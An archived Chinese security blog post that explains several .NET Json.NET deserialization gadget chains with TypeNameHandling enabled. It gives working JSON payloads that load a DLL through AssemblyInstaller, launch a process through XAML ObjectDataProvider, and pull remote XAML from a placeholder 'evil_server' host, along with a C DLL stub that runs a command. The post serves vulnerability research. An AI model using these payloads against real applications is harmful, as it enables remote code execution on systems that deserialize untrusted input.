---
title: dotnet 反序列化的另外几个gadget | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/several-other-gadgets-of-dotnet
published_at: '2022-01-21'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- .NET
summary: 前言 之前写了一些ysoserial.net工具中常见的gadget，文章放在了我的GitHub，这篇文章对其进行补充。
license: 版权归原作者所有
content_hash: sha256:2709a399df3ca0ab6375fd873f3eba5ebf78ecd1e2a6d3c2b0ba83d8d4a6b939
---

> **原文标题**：dotnet 反序列化的另外几个gadget | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/several-other-gadgets-of-dotnet>
> **发布日期**：2022-01-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# dotnet 反序列化的另外几个gadget

前言 之前写了一些ysoserial.net工具中常见的gadget，文章放在了我的GitHub，这篇文章对其进行补充。

Y4er2022年1月21日2 分钟阅读

[#.NET](/tags/.NET/)

文章目录

[前言](#前言)[System.Configuration.Install.AssemblyInstaller](#systemconfigurationinstallassemblyinstaller)[System.Windows.Forms.BindingSource](#systemwindowsformsbindingsource)[System.Activities.Presentation.WorkflowDesigner](#systemactivitiespresentationworkflowdesigner)[System.Windows.ResourceDictionary](#systemwindowsresourcedictionary)[Microsoft.Exchange.Management.SystemManager.WinForms.ExchangeSettingsProvider](#microsoftexchangemanagementsystemmanagerwinformsexchangesettingsprovider)

## 前言

之前写了一些ysoserial.net工具中常见的gadget，[文章放在了我的GitHub](https://github.com/Y4er/dotnet-deserialization/)，这篇文章对其进行补充。

全文以`json.net`反序列化为例，开启`TypeNameHandling.All`。

测试代码

```csharp
using Newtonsoft.Json;
using System.IO;

namespace ConsoleApp4
{
    internal class Program
    {
        static void Main(string[] args)
        {
            JsonConvert.DeserializeObject(File.ReadAllText(args[0]), new JsonSerializerSettings()
            {
                TypeNameHandling = TypeNameHandling.All
            });

        }
    }
}
```

## System.Configuration.Install.AssemblyInstaller

这个类在GAC中，它的Path属性中会进行`Assembly.LoadFrom(value)`

![image.png](./images/01.png)

那么构造json

```json
{
    "$type": "System.Configuration.Install.AssemblyInstaller,System.Configuration.Install, Version=4.0.0.0, Culture=neutral,PublicKeyToken=b03f5f7f11d50a3a",
    "Path": "file:///c:/somePath/MixedLibrary.dll"
}
```

其中Path属性需要是目标机器存在的一个dll。

**此处的dll如果为dotnet的dll，还需要通过HelpText属性的getter触发静态构造函数中的rce**。注意dll中需要标记RunInstaller并继承Installer

![image.png](./images/02.webp)

dll可以用混合程序集Mixed Assembly，直接修改这个项目：<https://github.com/noperator/CVE-2019-18935> 项目中sleep.c，修改为

```c
#include <windows.h>
#include <stdio.h>

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved)
{
    if (fdwReason == DLL_PROCESS_ATTACH)
        system("calc");
    return TRUE;
}
```

![image.png](./images/03.webp)

## System.Windows.Forms.BindingSource

这个可以触发任意的getter，刚好接上上面的AssemblyInstaller

```json
{
    "$type": "System.Windows.Forms.BindingSource, System.Windows.Forms,Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
    "DataMember": "HelpText",
    "dataSource": {
        "$type": "System.Configuration.Install.AssemblyInstaller, System.Configuration.Install, Version=4.0.0.0, Culture=neutral,PublicKeyToken=b03f5f7f11d50a3a",
        "Path": "file:///c:/somePath/MixedLibrary.dll"
    }
}
```

dataSource是个object类型的对象，放什么都行，他的DataMember调用setter时调用ResetList

![image.png](./images/04.webp)

![image.png](./images/05.png)

在GetList中

![image.png](./images/06.webp)

造成任意getter调用

## System.Activities.Presentation.WorkflowDesigner

也在GAC中，PropertyInspectorFontAndColorData属性会进行XamlParse.load，借助ObjectDataProvider可以RCE

![image.png](./images/07.webp)

```json
{"$type":"System.Activities.Presentation.WorkflowDesigner,System.Activities.Presentation, Version=4.0.0.0, Culture=neutral,PublicKeyToken=31bf3856ad364e35",
"PropertyInspectorFontAndColorData":"<ResourceDictionary xmlns=\"http://schemas.microsoft.com/winfx/2006/xaml/presentation\" xmlns:x=\"http://schemas.microsoft.com/winfx/2006/xaml\" xmlns:System=\"clr-namespace:System;assembly=mscorlib\" xmlns:Diag=\"clr-namespace:System.Diagnostics;assembly=system\"> <ObjectDataProvider x:Key=\"LaunchCalc\" ObjectType=\"{x:Type Diag:Process}\" MethodName=\"Start\"> <ObjectDataProvider.MethodParameters> <System:String>calc</System:String> </ObjectDataProvider.MethodParameters> </ObjectDataProvider></ResourceDictionary>"
}
```

限制：此类型的构造函数需要Single-Threaded-Apartment (STA)线程

## System.Windows.ResourceDictionary

可以从远程服务器下载xamlpayload，然后进行xamlreader.load

```json
{
    "__type": "System.Windows.Application, PresentationFramework,Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
    "Resources": {
        "__type": "System.Windows.ResourceDictionary,PresentationFramework, Version=4.0.0.0, Culture=neutral,PublicKeyToken=31bf3856ad364e35",
        "Source": "http://evil_server/EvilSite/Xamlpayload"
    }
}
```

Source的setter中

![image.png](./images/08.webp)

在GetObjectAndCloseStream

![image.png](./images/09.webp)

从MimeObjectFactory._objectConverters中拿到StreamToObjectFactoryDelegate委托调用，而_objectConverters可以通过自身Register方法注册。分析调用关系

![image.png](./images/10.webp)

在这里注册了XamlConverter

![image.png](./images/11.webp)

进行了XamlReader.Load()

## Microsoft.Exchange.Management.SystemManager.WinForms.ExchangeSettingsProvider

最后一个

![image.png](./images/12.webp)

调用binaryformatter，可以二次反序列化rce。

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**CVE-2022-22733 Apache ShardingSphere ElasticJob-UI RCE**](/posts/cve-2022-22733-apache-shardingsphere-elasticjob-ui-rce/)

[下一篇 →**CVE-2021-45456 Apache Kylin 命令注入**](/posts/cve-2021-45456-apache-kylin-command-injection/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年10月26日6 分钟阅读

## [dnlib使用](/posts/dnlib-usage/)

前言 看了老外的白皮书兴高采烈去挖洞了，然后发现人家挖洞是黑名单，我挖洞是白名单。需要自己找gadget，可是一个一个找构造函数、getter、setter是真的慢，干脆学一下 看能不能整个.net的tabby出来算求。

[#.NET](/tags/.NET/)[#dnlib](/tags/dnlib/)

[→](/posts/dnlib-usage/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年10月23日5 分钟阅读

## [dotnet反序列化新链学习](/posts/dotnet-new-gadget/)

@chudyPB在Hexacon 2023会议上发布了他的dotnet反序列化的研究白皮书，一个长达124页的pdf，这是我看过最强的一篇关于dotnet序列化漏洞的文章。

[#.NET](/tags/.NET/)

[→](/posts/dotnet-new-gadget/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年5月10日3 分钟阅读

## [Harmony dotnet中的动态patch](/posts/harmony-dotnet-patch/)

前言 想做一个类似于java agent的效果出来，hook某些函数来留后门。搜了一下有很多解决方案，但是都不友好。以下是其中一种Harmony框架的动态patch方案，这种方案更倾向于热更新。

[#.NET](/tags/.NET/)[#Harmony](/tags/Harmony/)

[→](/posts/harmony-dotnet-patch/)
